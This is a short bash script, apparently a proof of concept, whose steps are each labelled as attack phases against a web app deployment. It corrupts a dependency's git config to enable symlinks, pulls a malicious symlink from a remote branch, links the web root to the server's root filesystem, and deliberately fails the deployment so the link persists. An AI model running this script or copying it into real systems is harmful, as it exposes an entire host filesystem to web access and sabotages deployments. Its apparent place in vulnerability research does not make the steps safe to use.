#!/bin/bash
echo "[ATTACK] Phase 1: Running npm install..."
npm install

echo "[ATTACK] Phase 2: Modifying .git/config..."
echo -e "\n[core]\n\tsymlinks = true" >> ./node_modules/portal/.git/config

echo "[VERIFICATION] Displaying content of .git/config to confirm corruption:"
echo "==================== .git/config START ===================="
cat ./node_modules/portal/.git/config
echo "==================== .git/config END ======================"

echo "[ATTACK] Phase 3: Switching remote branch..."
git remote set-branches origin 'symlink-branch'

echo "[ATTACK] Phase 4: Pulling the malicious symlink..."
git fetch --depth 1 origin symlink-branch
git reset --hard origin/symlink-branch

echo "[ATTACK] Phase 5: Attempting to make the symlink persist in wwwroot..."
ln -s / /home/site/wwwroot/persistent_symlink

echo "[ATTACK] Phase 6: Sabotaging the deployment to prevent recycle..."
exit 1
